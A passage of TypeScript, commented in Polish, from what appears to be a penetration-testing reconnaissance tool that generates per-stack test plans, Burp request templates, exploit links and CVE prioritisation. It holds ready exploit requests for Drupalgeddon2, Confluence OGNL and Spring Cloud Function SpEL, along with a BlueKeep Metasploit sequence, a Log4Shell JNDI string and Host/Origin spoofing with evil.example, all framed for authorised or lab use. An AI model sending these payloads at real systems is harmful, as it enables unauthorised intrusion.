    const eol = (f.eolStatus || []).find(e => e.name.toLowerCase() === t.name.toLowerCase() && (!t.version || e.version === t.version));
    const ids = techCveIds(f, { name: t.name, version: t.version || undefined, source: "fingerprint" });
    const verPoC = (f.versionExploits?.[`${t.name} ${t.version || ""}`.toLowerCase()] || []).length;
    const state = !t.version ? "wersja nieujawniona — potwierdź nmap -sV/whatweb/plik changelog" : eol ? (eol.supported ? `✅ wspierany${eol.latest ? ` (najnowsza ${eol.latest})` : ""}` : `🔴 EOL${eol.eol ? ` od ${eol.eol}` : ""}`) : "brak danych EOL (sprawdź endoflife.date)";
    lines.push(`• ${t.name}${t.version ? ` ${t.version}` : ""} — ${state}${ids.length ? ` · CVE: ${ids.slice(0, 5).join(", ")}` : ""}${verPoC ? ` · gotowe PoC dla wersji: ${verPoC} (sekcja Podatności → Exploity dla wersji)` : ""}`);
  }
  const has = (re: RegExp) => re.test(stack);
  const cmdHost = f.hostname || f.ip || "<host>";
  if (has(/wordpress|woocommerce/) || f.wpChecks?.length) lines.push("• WordPress: WPScan (`wpscan --url https://" + cmdHost + " --enumerate vp,vt,u --plugins-detection mixed`) + Burp Repeater na `/wp-json/wp/v2/users`, `/xmlrpc.php`, `/?author=1`; sprawdź wersje wtyczek/motywów w `?ver=` i CVE w WPScan/Exploit-DB. Dowód: wersja + wynik enumerate + żądanie/odpowiedź.");
  if (has(/drupal|joomla|magento|prestashop/)) lines.push("• CMS: sprawdź `/CHANGELOG.txt`, `/administrator/`, `/admin`, `/user/login`, `/core/CHANGELOG.txt`; wersję potwierdź plikiem/README; CVE per komponent (Exploit-DB/WPScan/Droopescan). Burp: Param Miner na ukryte parametry i nagłówki." + (has(/drupal/) ? " Drupal: CVE-2018-7600 (Drupalgeddon2) — gotowy szkic POST w Burp Repeater poniżej; potwierdź wersję < 7.58 / < 8.3.9 / < 8.4.8 / < 8.5.1." : ""));
  if (has(/confluence|atlassian|jira/)) lines.push("• Confluence/Jira: sprawdź wersję (`/login.action`, `/status`, nagłówki), OGNL w ścieżce URL (CVE-2022-26134, CVE-2023-22527) oraz dostęp do /admin; Burp Repeater 1:1 z payloadem z gotowego szkicu poniżej, tylko w RoE. Dowód: odpowiedź z wynikiem `id`/status lub callback.");
  if (has(/php|laravel|symfony|codeigniter/)) lines.push("• PHP: LFI/PHP filter chains i wrappery (`php://filter/convert.base64-encode/resource=index.php`), debug mode (`/_ignition/execute-solution`, `.env`), SSTI (Twig/Blade `{{7*7}}`); Burp Repeater/Intruder, Backslash Powered Scanner; dowód: treść pliku/obliczony marker.");
  if (has(/java|spring|tomcat|struts|log4j|weblogic|jboss/)) lines.push("• Java: JNDI/Log4Shell (`${jndi:ldap://<collaborator>/a}`), deserializacja (ysoserial/Java Deserialization Scanner), Spring Boot `/actuator`, `/jolokia`, `/invoker`, Spring Cloud Function `/functionRouter` (CVE-2022-22963 — nagłówek routing-expression, szkic poniżej); Burp Collaborator Everywhere + Hackvertor; dowód: callback DNS/HTTP Collaboratora.");
  if (has(/asp\.?net|iis|\.net|dotnet/)) lines.push("• ASP.NET/IIS: `__VIEWSTATE` (brak MAC = RCE), `machineKey` w `web.config`, `elmah.axd`, `trace.axd`, krótkie nazwy plików (`*.aspx~`); Burp Repeater + dekoder ViewState; dowód: status/treść lub callback.");
  if (has(/node|express|next\.?js|nuxt/)) lines.push("• Node/Express/Next: prototype pollution (`__proto__`), NoSQL injection w JSON body (`{\"$ne\":null}`), SSRF w parametrach URL, source maps `/_next/static/...`; Burp Repeater/Intruder + Collaborator; dowód: zmiana odpowiedzi/callback.");
  if (has(/graphql/) || (f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e))) lines.push("• GraphQL: BApp InQL — introspekcja schematu, mutacje, autoryzacja per pole; Repeater: batching, depth limit, aliasy; dowód: schema + odpowiedź z danymi innego konta (IDOR).");
  if (has(/jwt|oauth|openid|saml|sso/) || (f.cookieIssues || []).some(c => /jwt/i.test(c))) lines.push("• JWT/OAuth/SAML: JWT Editor (alg=none, key confusion, kid traversal), SAML Raider (signature stripping, XXE), sprawdź rotację tokenów i scope; dowód: zaakceptowany zmodyfikowany token.");
  if (has(/nginx|apache|httpd|litespeed|caddy/)) lines.push("• Serwer WWW: path traversal/alias (`/static/../`), ujawnione `.git/`, `.env`, backupy (`index.php~`, `.bak`, `.old`), wadliwe przepisywanie URL; Burp Repeater + Intruder (mała lista RoE); dowód: kod 200 i treść pliku.");
  if (has(/react|angular|vue|svelte/) || (f.pageInfo?.sourceMaps || []).length) lines.push("• SPA/frontend: pobierz JS i source maps z HTTP history, wyszukaj endpointy/klucze/flagi; DOM Invader (Burp) do DOM XSS, Repeater na API z SPA; dowód: endpoint/sekret z mapy lub wykonany marker.");
  if ((f.pageInfo?.endpoints || []).length) lines.push(`• API/endpointy z JS (${f.pageInfo!.endpoints.length}): BApp Autorize (podmiana sesji A↔B), IDOR (zmiana ID), metody PUT/DELETE/PATCH tylko w RoE, rate limiting; Kali: katana (crawl JS), dirsearch/ffuf (ścieżki); dowód: żądanie/odpowiedź dla dwóch kont testowych.`);
  if ((f.pageInfo?.params || []).length) lines.push(`• Parametry z JS/formularzy (${f.pageInfo!.params!.length}): ${f.pageInfo!.params!.slice(0, 15).join(", ")} — testuj XSS (dalfox), wstrzyknięcia poleceń (commix), SQLi (sqlmap) i NoSQLi, SSRF lub otwarte przekierowanie (interactsh-client/Collaborator) tylko w RoE; dowód: żądanie/odpowiedź + callback.`);
  if ((f.pageInfo?.jsLibraries || []).length) lines.push(`• Biblioteki JS z wersją: ${f.pageInfo!.jsLibraries!.slice(0, 12).join(", ")} — porównaj z NVD/OSV/Retire.js; stare wersje jQuery/Bootstrap/Angular/React mają znane CVE; dowód: wersja z pliku + CVE/PoC.`);
  if ((f.pageInfo?.forms || 0) > 0) lines.push(`• Formularze (${f.pageInfo!.forms}, w tym z hasłem: ${f.pageInfo!.passwordForms || 0}): HTTPS, POST dla haseł, token CSRF, walidacja serwerowa, komunikaty bez enumeracji kont, lockout; Burp Intercept/Repeater; dowód: porównanie żądań z/bez tokenu.`);
  if ((f.portDetails || []).some(p => [3306, 5432, 6379, 27017, 9200, 1433, 1521, 5984, 9042, 8086, 7474].includes(p.port))) lines.push("• Bazy danych na publicznych portach: potwierdź wersję bannerem (`nmap -sV`), sprawdź anonimowy dostęp tylko odczytem, brak uwierzytelnienia = eskalacja; dowód: banner + wynik `SELECT VERSION()`/`PING` własnym kontem testowym.");
  if (!lines.length) lines.push("• Brak wykrytych technologii — najpierw fingerprint (`nmap -sV`, `whatweb`, nagłówki `curl -skI`), potem dobierz testy do stosu.");
  lines.push("• Zasada dowodu: dla każdego testu zapisz narzędzie, komendę/żądanie, czas i odpowiedź; potwierdzenie wersji (nagłówek + plik) musi poprzedzać jakikolwiek payload z PoC.");
  return lines;
}
/** Gotowe szkice żądań HTTP do wklejenia w Burp Repeater (Raw) dla tego celu. */
/** Gotowe szkice payloadów/Burp dla konkretnych, groźnych podatności aplikacyjnych (tylko w RoE/labie). */
function techPayloadTemplates(f: Facts): string[] {
  const host = f.hostname || f.ip || "<host>";
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""} ${(f.cves || []).join(" ")} ${(f.cveDetails || []).map(c => `${c.id} ${c.title || ""}`).join(" ")}`.toLowerCase();
  const hasCve = (id: string) => (f.cveDetails || []).some(c => c.id.toUpperCase() === id);
  const out: string[] = [];
  if (/drupal/.test(stack) || hasCve("CVE-2018-7600")) {
    out.push(`# Drupalgeddon2 (CVE-2018-7600) — Drupal 7 < 7.58 oraz 8.3 < 8.3.9 / 8.4 < 8.4.8 / 8.5 < 8.5.1. Najpierw potwierdź wersję (CHANGELOG.txt / odpowiedź) i używaj wyłącznie kopii/labu w RoE. Marker: id/whoami, bez niszczących poleceń.\nPOST /user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax HTTP/1.1\nHost: ${host}\nContent-Type: application/x-www-form-urlencoded\nConnection: close\n\nform_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id\n# Drupal 8: ten sam payload na /user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax`);
  }
  if ((f.openPorts || []).includes(3389) || (f.portDetails || []).some(p => p.port === 3389) || hasCve("CVE-2019-0708") || /windows|rdp/.test(stack)) {
    out.push(`# BlueKeep (CVE-2019-0708) — RDP pre-auth RCE (Windows 7 / 2008 / 2008 R2). To NIE jest test HTTP: Burp służy tylko do zapisu ruchu, jeśli używasz tunelu/proxy. Najpierw nieinwazyjnie: nmap -sV -p 3389 ${host} --script rdp-ntlm-info (OS/wersja). Test exploita wyłącznie w labie/kopii — moduł MSF może wywołać BSOD/restart!\n# msfconsole: use exploit/windows/rdp/cve_2019_0708_bluekeep_rce ; set RHOSTS ${host} ; set RPORT 3389 ; check (payload dopiero po check w labie)\n# Burp: dla samego RDP Repeater nie ma zastosowania — udokumentuj wersję z nmap i wynik check.`);
  }
  if (/confluence|atlassian|jira/.test(stack) || hasCve("CVE-2022-26134") || hasCve("CVE-2023-22527")) {
    out.push(`# Confluence OGNL (CVE-2022-26134; pokrewne CVE-2023-22527) — najpierw potwierdź produkt/wersję (/login.action, /status, nagłówki) i zakres RoE. Payload OGNL w ścieżce URL (marker id; bez niszczących komend).\nGET /%24%7B%28%23a%3D%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%29%7D/ HTTP/1.1\nHost: ${host}\nConnection: close\n# Dekodowany payload: \${(#a=@java.lang.Runtime@getRuntime().exec("id"))} — w Repeaterze wklej zakodowaną ścieżkę 1:1, obserwuj treść odpowiedzi (wynik id) i status.`);
  }
  if (/spring|spring cloud|function router|spring-cloud-function/.test(stack) || hasCve("CVE-2022-22963")) {
    out.push(`# Spring Cloud Function SpEL (CVE-2022-22963) — dotyczy spring-cloud-function 3.1.6 / 3.2.2 (i starszych w konfiguracji routing). Najpierw potwierdź endpoint /functionRouter i wersję; test tylko w labie/RoE.\nPOST /functionRouter HTTP/1.1\nHost: ${host}\nspring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("id")\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 4\nConnection: close\n\ntest\n# Dowód: wynik polecenia w odpowiedzi/body albo callback OOB (Collaborator/interactsh-client), jeśli wynik jest ukryty.`);
  }
  return out;
}
function burpRawTemplates(f: Facts): string {
  const host = f.hostname || f.ip || "<host>";
  const rawUrl = f.httpFinalUrl || f.webUrls?.[0] || `https://${host}/`;
  let basePath = "/";
  try { const u = new URL(/^https?:\/\//i.test(rawUrl) ? rawUrl : `https://${rawUrl}`); basePath = `${u.pathname || "/"}${u.search || ""}`; } catch {}
  const firstEndpoint = (f.pageInfo?.endpoints || []).find(e => /^\//.test(e)) || (f.pageInfo?.endpoints || [])[0];
  const ep = firstEndpoint ? (firstEndpoint.startsWith("/") ? firstEndpoint : `/${firstEndpoint}`) : "";
  const out: string[] = [];
  out.push(`# 1) Bazowy GET — sprawdź nagłówki, cookies, body\nGET ${basePath} HTTP/1.1\nHost: ${host}\nUser-Agent: Mozilla/5.0\nAccept: */*\nConnection: close`);
  out.push(`# 2) OPTIONS — dozwolone metody i Allow\nOPTIONS ${basePath} HTTP/1.1\nHost: ${host}\nConnection: close`);
  out.push(`# 3) CORS — test odbicia obcego Origin (podatne, gdy ACAO = evil.example i ACAC: true)\nGET ${basePath} HTTP/1.1\nHost: ${host}\nOrigin: https://evil.example\nConnection: close`);
  out.push(`# 4) VHost / routing — podstaw subdomenę z CT jako Host\nGET / HTTP/1.1\nHost: <subdomena-z-CT>\nConnection: close`);
  if (ep) out.push(`# 5) Endpoint z JS (${ep}) — autoryzacja/IDOR: podmieniaj token/cookie konta A na B\nGET ${ep} HTTP/1.1\nHost: ${host}\nAuthorization: Bearer <token-A>\nCookie: <sesja-A>\nConnection: close`);
  if (f.pageInfo?.forms) out.push(`# 6) Formularz logowania — metoda, CSRF, Origin (zamień dane na konto testowe)\nPOST ${basePath} HTTP/1.1\nHost: ${host}\nContent-Type: application/x-www-form-urlencoded\nOrigin: https://evil.example\nConnection: close\n\nusername=<test>&password=<test>`);
  if (f.pageInfo?.endpoints?.length) out.push(`# 7) Collaborator — dla parametrów URL/host/plik w endpointach podstaw adres Collaboratora\n#    (Burp → Collaborator → Copy to clipboard), obserwuj DNS/HTTP callback.`);
  if (f.edgeProvider || f.waf || f.mainCname || f.httpRedirects?.length) out.push(`# 8) Host header / X-Forwarded-* — sprawdź routing, cache poisoning i odbicie w linkach (oczekiwany dowód: inna treść/redirect niż dla właściwego Host)\nGET ${basePath} HTTP/1.1\nHost: evil.example\nX-Forwarded-Host: evil.example\nX-Forwarded-For: 127.0.0.1\nConnection: close`);
  if (ep || f.pageInfo?.endpoints?.length) out.push(`# 9) JSON API — test walidacji/NoSQLi/mass assignment (podmień body na realne pole z JS; dowód: zmiana obiektu/odpowiedzi)\nPOST ${ep || "/api/"} HTTP/1.1\nHost: ${host}\nContent-Type: application/json\nAuthorization: Bearer <token-testowy>\nConnection: close\n\n{"id":1,"role":"admin","__proto__":{"isAdmin":true}}`);
  if ((f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e)) || /graphql/.test(`${(f.technologies || []).map(t => t.name).join(" ")}`.toLowerCase())) out.push(`# 10) GraphQL — introspekcja i autoryzacja per field (BApp InQL robi to automatycznie; dowód: schema lub dane obiektu B dla sesji A)\nPOST /graphql HTTP/1.1\nHost: ${host}\nContent-Type: application/json\nConnection: close\n\n{"query":"{__schema{types{name fields{name}}}}"}`);
  if ((f.cookieIssues || []).some(c => /jwt/i.test(c)) || /jwt|oauth|openid|keycloak|auth0/.test(`${(f.technologies || []).map(t => t.name).join(" ")} ${f.serverHeader || ""}`.toLowerCase())) out.push(`# 11) JWT — sprawdź alg=none / słaby sekret / kid (BApp JWT Editor; dowód: zaakceptowany zmodyfikowany token albo wyraźne odrzucenie)\nGET ${basePath} HTTP/1.1\nHost: ${host}\nAuthorization: Bearer <token-z-konta-A>\nConnection: close`);
  if (f.robotsDisallow?.length) out.push(`# 12) Ścieżka z robots.txt (${f.robotsDisallow[0]}) — sprawdź, czy nie jest publicznie dostępna bez uwierzytelnienia (tylko odczyt w RoE)\nGET ${f.robotsDisallow[0].startsWith("/") ? f.robotsDisallow[0] : `/${f.robotsDisallow[0]}`} HTTP/1.1\nHost: ${host}\nConnection: close`);
  if ((f.httpMethods || []).some(m => ["PUT", "DELETE", "PATCH"].includes(m)) || f.pageInfo?.forms) out.push(`# 13) Metoda zapisu / override — sprawdź, czy PUT/DELETE lub X-HTTP-Method-Override przechodzi na spokojnym zasobie (dowód: status i zmiana stanu testowego obiektu)\nPUT ${basePath} HTTP/1.1\nHost: ${host}\nX-HTTP-Method-Override: PUT\nContent-Type: application/json\nConnection: close\n\n{"test":"burp-marker"}`);
  const techTemplates = techPayloadTemplates(f);
  if (techTemplates.length) out.push(...techTemplates);
  return out.join("\n\n");
}
/** Konkretne zadania w Burp Suite wynikające z ustaleń tego skanu: ustalenie → narzędzie/akcja → dowód do raportu. */
function burpFindingPlaybook(f: Facts): string[] {
  const lines: string[] = [];
  const item = (finding: string, tool: string, action: string, proof: string) => lines.push(`• ${finding}\n   Burp: ${tool} — ${action}\n   Dowód: ${proof}`);
  if (f.corsIssues?.length) item(`CORS (${f.corsIssues.length} problemów)`, "Repeater (lub Intruder z listą Originów)", "wyślij żądanie z Origin: https://evil.example oraz Origin: null; sprawdź ACAO i Access-Control-Allow-Credentials", "odpowiedź z ACAO odbijającym obcy Origin przy credentials (zrzut nagłówków)");
  if (f.cookieIssues?.length || (f.pageInfo?.passwordForms || 0) > 0) item(`Cookies/formularze logowania${f.cookieIssues?.length ? ` (${f.cookieIssues.length} uwag)` : ""}`, "Proxy → HTTP history → Cookies + Intercept", "przechwyć logowanie i porównaj Set-Cookie przed/po; sprawdź Secure/HttpOnly/SameSite, Domain, rotację i ciasteczka po wylogowaniu", "para Set-Cookie przed i po logowaniu + ocena flag");
  if (f.htmlSecrets?.length) item(`Sekrety/tokeny w HTML (${f.htmlSecrets.length})`, "HTTP history / Logger++ (filtr po fragmencie sekretu)", "znajdź wszystkie odpowiedzi ujawniające wartość (aby ustalić zasięg); NIE loguj pełnych kluczy w raporcie", "zredagowany fragment + lista URL-i ujawniających sekret + plan rotacji");
  if (f.pageInfo?.sourceMaps?.length) item(`Source maps (${f.pageInfo.sourceMaps.length})`, "Site map + Repeater (pobierz mapę przez proxy)", "pobierz pliki .map, wyszukaj endpointy/klucze (gitleaks/grep), porównaj z listą endpointów z JS", "zredagowany ślad z mapy + lista endpointów/sekwencji do testu");
  if ((f.pageInfo?.endpoints?.length || 0) > 0) item(`Endpointy/API z JS (${f.pageInfo!.endpoints!.length})`, "Repeater + BApp Autorize + Param Miner", "wyślij każdy endpoint z tokenem konta testowego A, potem B (Autorize flaguje obejście); Param Miner na ukryte parametry/nagłówki", "odpowiedź z danymi obiektu B dla sesji A albo wyraźna różnica uprawnień");
  if ((f.pageInfo?.forms || 0) > 0) item(`Formularze (${f.pageInfo!.forms}${f.pageInfo!.passwordForms ? `, ${f.pageInfo!.passwordForms} z hasłem` : ""})`, "Intercept + Repeater", "sprawdź metodę (POST dla haseł), token CSRF (usuń/podmień), walidację serwerową (zmień/usuń pole), nagłówki Origin/Referer", "żądanie i odpowiedź po manipulacji + porównanie z poprawnym żądaniem");
  if (f.openAdminPanels?.length) item(`Publiczne panele admin (${f.openAdminPanels.length})`, "Intercept/Repeater", "przechwyć logowanie: polityka haseł, komunikaty błędów (enumeracja kont), MFA, lockout po kontrolowanej serii prób; bez brute-force poza RoE", "żądanie logowania + dowód MFA/lockoutu (lub ich braku)");
  if ((f.httpMethods || []).some(m => ["PUT", "DELETE", "PATCH", "TRACE", "CONNECT"].includes(m))) item(`Metody HTTP (${(f.httpMethods || []).filter(m => ["PUT", "DELETE", "PATCH", "TRACE", "CONNECT"].includes(m)).join(", ")})`, "Repeater (OPTIONS, a potem metoda z listy na spokojnym zasobie)", "porównaj statusy i Allow z GET; X-HTTP-Method-Override jako wariant", "żądanie + status i treść odpowiedzi dla każdej metody");
  if (f.kevCves?.length || f.cveDetails?.length) item(`CVE${f.kevCves?.length ? ` (KEV: ${f.kevCves.length})` : ""}`, "Repeater 1:1 z payloadem z PoC + proxy dla msfconsole", "wklej payload z exploitów w Repeaterze w miejsce wskazane w PoC; ruch z modułu MSF przepuść przez Burp (HTTP history = dowód)", "żądanie i odpowiedź + czas wykonania; przy MSF wynik check i ruch z proxy");
  if (f.wpChecks?.length || (f.technologies || []).some(t => /wordpress/i.test(t.name))) item("WordPress", "WPScan + Repeater/Intruder", "sprawdź /wp-json/wp/v2/users, ?author=1, /xmlrpc.php, REST API i nonce wtyczek; wersje wtyczek porównaj z CVE", "lista użytkowników/wersji + żądania z Repeatera");
  if ((f.cookieIssues || []).some(c => /jwt/i.test(c)) || /jwt|oauth|openid|saml|sso|keycloak|auth0/.test(`${(f.technologies || []).map(t => t.name).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""}`.toLowerCase())) item("JWT / OAuth / SAML", "BApp JWT Editor / SAML Raider + Repeater", "alg=none, key confusion, kid traversal (JWT); signature stripping/XXE (SAML); porównaj tokeny dwóch kont testowych", "zaakceptowany zmodyfikowany token albo wyraźne odrzucenie z kodem błędu");
  if ((f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e)) || /graphql/.test(`${(f.technologies || []).map(t => t.name).join(" ")}`.toLowerCase())) item("GraphQL", "BApp InQL + Repeater", "introspekcja schematu, mutacje/subskrypcje, autoryzacja per field, batching i depth limit", "zrzut schematu albo dane obiektu B dla sesji A");
  if (f.waf || f.edgeProvider) item(`WAF/CDN (${[f.waf, f.edgeProvider].filter(Boolean).join(" / ")})`, "Repeater + Turbo Intruder", "szukaj originu (historyczne DNS/CT, subdomeny), testuj Host/X-Forwarded-Host; precyzyjne warianty żądań bez agresywnego fuzzingu", "odpowiedź różniąca origin od CDN albo potwierdzenie filtracji WAF (status/body)");
  if (f.passwordFormCacheIssue) item("Cache'owanie stron z hasłem", "Repeater (2× żądanie) + przeglądarka", "sprawdź nagłówki Cache-Control/Age/X-Cache i czy odpowiedź z danymi logowania jest współdzielona między użytkownikami", "nagłówki cache + ta sama odpowiedź dla dwóch sesji testowych");
  if (f.httpRedirects?.length || f.httpFinalUrl) item("Przekierowania / finalny host", "Repeater (bez auto-follow i z follow)", "przejdź każdy hop, sprawdź Location i cel końcowy; testuj parametr przekierowania na obcy host", "łańcuch 301/302 z nagłówkami Location i porównanie celu");
  if (f.mixedContent?.length || f.sriIssues?.length) item(`Zasoby zewnętrzne (mixed content: ${f.mixedContent?.length || 0}, bez SRI: ${f.sriIssues?.length || 0})`, "Site map + HTTP history", "zidentyfikuj skrypty/stylesheety ładowane po HTTP lub bez integrity; oceń możliwość podmiany", "lista URL-i podatnych na podmianę + nagłówki odpowiedzi");
  if (f.robotsDisallow?.length || f.sitemaps?.length) item(`Ścieżki z robots.txt/sitemap (${(f.robotsDisallow?.length || 0) + (f.sitemaps?.length || 0)})`, "Repeater + Site map", "sprawdź ścieżki z robots.txt i sitemap.xml pod kątem dostępu bez autoryzacji (tylko odczyt w RoE)", "żądanie + status/treść dla każdej istotnej ścieżki");
  if (f.securityScore !== undefined && f.securityScore < 75) item(`Nagłówki bezpieczeństwa (${f.securityScore}%)`, "HTTP history (filtr odpowiedzi) + Repeater", "potwierdź brakujące nagłówki (HSTS, CSP, X-Frame-Options, X-Content-Type-Options, Referrer-Policy, Permissions-Policy) w odpowiedziach różnych ścieżek", "lista nagłówków odpowiedzi per URL + wskazanie braków");
  if (!lines.length) return ["Brak szczegółowych ustaleń do dopasowania — wykonaj baseline w Burpie: Target → Scope → Add cel, Proxy → HTTP history (Site map), Repeater dla każdego parametru z kontrolowanymi wartościami testowymi, a potem wróć do tej karty po wzbogaceniu skanu."];
  lines.push("• Zawsze: zapisuj żądanie/odpowiedź (Burp → Save items / kopiuj jako curl), oznaczaj kolorami (czerwony = potwierdzone, żółty = hipoteza) i dodawaj czas wykonania — to format dowodu w raporcie.");
  return lines;
}
/** Bezpośrednie, zweryfikowane linki exploitów dla CVE (HTML) — pierwszeństwo przed wyszukiwarkami.
 *  Gdy brak zweryfikowanego PoC, dołączane są precyzyjne linki-wyszukiwarki gotowych payloadów (z jasnym oznaczeniem). */
function verifiedLinksHtml(f: Facts, ids: string[], perCve = 3): string {
  const parts: string[] = [];
  for (const id of uniq(ids.filter(x => /^CVE-\d{4}-\d+$/i.test(x)).map(x => x.toUpperCase())).slice(0, 6)) {
    const links = (f.exploitPoCs?.[id] || []).slice(0, perCve);
    const meta = (f.cveDetails || []).find(c => c.id.toUpperCase() === id);
    if (!links.length) {
      parts.push(`${esc(id)}: brak zweryfikowanego bezpośredniego PoC w tym przebiegu skanowania — szukaj gotowych payloadów: ${cveSearchLinksHtml(id)}`);
      continue;
    }
    for (const l of links) {
      parts.push(`${esc(id)} [${esc(l.source)}] ${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)}${l.note ? ` (${esc(l.note)})` : ""}${l.versionMatch ? " 🎯 prawdopodobnie dla wykrytej wersji" : ""}${msfUseHint(l.url, f.hostname || f.ip, id)} · ${esc(burpTipFor(l, `${meta?.title || ""} ${(meta?.description || "").slice(0, 300)}`))}`);
    }
    if (links.length < 2) parts.push(`${esc(id)} — więcej źródeł/payloadów: ${cveSearchLinksHtml(id)}`);
  }
  return parts.length ? `<br>✅ <b>Zweryfikowane bezpośrednie linki do exploitów (strony PoC / moduły MSF) oraz wyszukiwarki payloadów:</b><br>${parts.join("<br>")}` : "";
}
async function addCveEnrichment(facts: Facts, out: Card[]): Promise<void> {
  const cves = uniq((facts.cves || []).filter(c => /^CVE-\d{4}-\d+$/i.test(c)).map(c => c.toUpperCase())).slice(0, CONFIG.CVE_LIMIT);
  if (!cves.length) return;
  const [epssResp, kevFeed] = await Promise.all([
    getJson(`https://api.first.org/data/v1/epss?cve=${encodeURIComponent(cves.join(","))}`),
    getKevFeed(),
  ]);
  facts.kevFeedCount = kevFeed.size;
  const epssMap = new Map<string, any>();
  for (const item of epssResp?.data || []) epssMap.set(String(item.cve).toUpperCase(), item);
  const sorted = cves.slice().sort((a, b) => Number(epssMap.get(b)?.epss || 0) - Number(epssMap.get(a)?.epss || 0));
  // CIRCL: rekord CVE dla każdego ID — daje KEV, CVSS, opis i referencje bez klucza i z CORS.
  const circlMap = new Map<string, CveMeta>();
  await mapLimit(cves, 8, async (id) => {
    const rec = await getJson(`https://cve.circl.lu/api/vulnerability/${encodeURIComponent(id)}`);
    const parsed = parseCveOrgRecord(id, rec);
    if (parsed) circlMap.set(id, parsed);
    return null;
  });
  const detailedIds = sorted.slice(0, CONFIG.CVE_DETAIL_LIMIT);
  const details = await mapLimit(detailedIds, 2, async (id) => {
    const nvd = await getJson(`https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=${encodeURIComponent(id)}`);
    const kev = circlMap.get(id)?.kev || false;
    const vuln = nvd?.vulnerabilities?.[0]?.cve;
    if (vuln) {
      const cvss = parseNvdCvss(vuln.metrics);
      const description = (vuln.descriptions || []).find((x: any) => x.lang === "en")?.value || "";
      const cwe = (vuln.weaknesses || []).flatMap((w: any) => w.description || []).map((x: any) => x.value).find(Boolean);
      return { id, cvss: cvss.score, cvssVector: cvss.vector, severity: cvss.severity, title: description.slice(0, 220), description, cwe, published: vuln.published, refs: (vuln.references || []).map((r: any) => r.url).filter(Boolean), kev, affected: affectedRangesFromNvd(vuln) } as CveMeta;
    }
    const parsedCircl = circlMap.get(id);
    if (parsedCircl) return parsedCircl;
    // Ostatnia deska ratunku: CVE.org (MITRE CVE Services) — publiczne, bez klucza.
    const cveorg = await getJson(`https://cveawg.mitre.org/api/cve/${encodeURIComponent(id)}`);
    return parseCveOrgRecord(id, cveorg) || ({ id, kev } as CveMeta);
  });
  const detailMap = new Map(details.filter(Boolean).map(item => [item.id.toUpperCase(), item]));
  const all: CveMeta[] = cves.map(id => {
    const epss = epssMap.get(id);
    const baseMeta = detailMap.get(id) || circlMap.get(id) || { id };
    const kf = kevFeed.get(id);
    return {
      ...baseMeta,
      id,
      kev: !!(baseMeta.kev || kf),
      kevDue: baseMeta.kevDue || kf?.due,
      kevAdded: baseMeta.kevAdded || kf?.added,
      kevRansomware: baseMeta.kevRansomware || kf?.ransomware,
      epss: epss ? Number(epss.epss) : undefined,
      percentile: epss ? Number(epss.percentile) : undefined,
    };
  });
  all.sort((a, b) => (b.kev ? 1 : 0) - (a.kev ? 1 : 0) || (b.epss || 0) - (a.epss || 0) || (b.cvss || 0) - (a.cvss || 0));
  facts.cveDetails = all;
  facts.kevCves = all.filter(c => c.kev).map(c => c.id);
  await addVerifiedExploits(facts);
  const best = all.find(c => c.epss !== undefined);
  if (best?.epss !== undefined) { facts.epssMax = best.epss; facts.epssCve = best.id; }
  const rows: Row[] = [];
  if (facts.kevCves.length) rows.push({ k: "🔥 CISA KEV", v: `CISA KEV — podatności aktywnie wykorzystywane w atakach (${facts.kevCves.length}): ${facts.kevCves.join(", ")}` });
  if (best?.epss !== undefined) rows.push({ k: "Najwyższy EPSS", v: `${best.id} — ${(best.epss * 100).toFixed(2)}% (przewidywane prawdopodobieństwo wykorzystania w ciągu 30 dni; EPSS)` });
  { const withPoc = Object.entries(facts.exploitPoCs || {}).filter(([, v]) => v.length); if (withPoc.length) rows.push({ k: "✅ Zweryfikowane PoC", v: withPoc.map(([id, links]) => `${id}: ${links.length} bezpośrednich linków (Exploit-DB/MSF/GitHub/OSV) — szczegóły w Attack surface → Podatności i exploity`).join("\n") }); else if (cves.length) rows.push({ k: "PoC", v: "Brak zweryfikowanych bezpośrednich PoC w tym przebiegu skanowania (API lub zewnętrzne strony były niedostępne) — skorzystaj z wyszukiwarek w karcie „CVE — źródła i PoC”." }); }
  for (const cve of all) {
    const bits: string[] = [];
    if (cve.kev) bits.push(`🔥 KEV${cve.kevDue ? ` (łatka do ${cve.kevDue.slice(0, 10)})` : ""}${cve.kevRansomware ? ` · ransomware: ${cve.kevRansomware}` : ""}`);
    if (cve.cvss !== undefined) bits.push(`CVSS ${cve.cvss}${cve.severity ? ` ${cve.severity}` : ""}`);
    if (cve.epss !== undefined) bits.push(`EPSS ${(cve.epss * 100).toFixed(2)}%${cve.percentile !== undefined ? ` (p${(cve.percentile * 100).toFixed(1)})` : ""}`);
    if (cve.cwe) bits.push(String(cve.cwe).slice(0, 60));
    if (cve.affected?.length) bits.push(`podatne wersje: ${cve.affected[0].slice(0, 60)}`);
    const suffix = cve.title ? ` — ${cve.title}` : "";
    rows.push({ k: cve.id, v: `${bits.join(" · ")}${suffix}`.slice(0, 600) || "—" });
  }
  out.push({ title: "🎯 CVE — priorytetyzacja (CVSS / EPSS / KEV)", rows });
}
async function addPeeringDb(asn: string, facts: Facts, out: Card[]): Promise<void> {
  const asnNum = asnNumber(asn);
  if (!asnNum) return;
  const d = await getJson(`https://www.peeringdb.com/api/net?asn=${encodeURIComponent(asnNum)}`);
  const net = d?.data?.[0];
  if (!net) return;
  facts.peeringName = net.name;
  facts.peeringIx = typeof net.ix_count === "number" ? net.ix_count : facts.peeringIx;
  facts.peeringFac = typeof net.fac_count === "number" ? net.fac_count : undefined;
  if (net.name) setIfEmpty(facts, "asnName", net.name);
  out.push({ title: "🛰️ PeeringDB — sieć", rows: [
    { k: "Nazwa", v: net.name || "—" },
    { k: "ASN", v: net.asn ? `AS${net.asn}` : "—" },
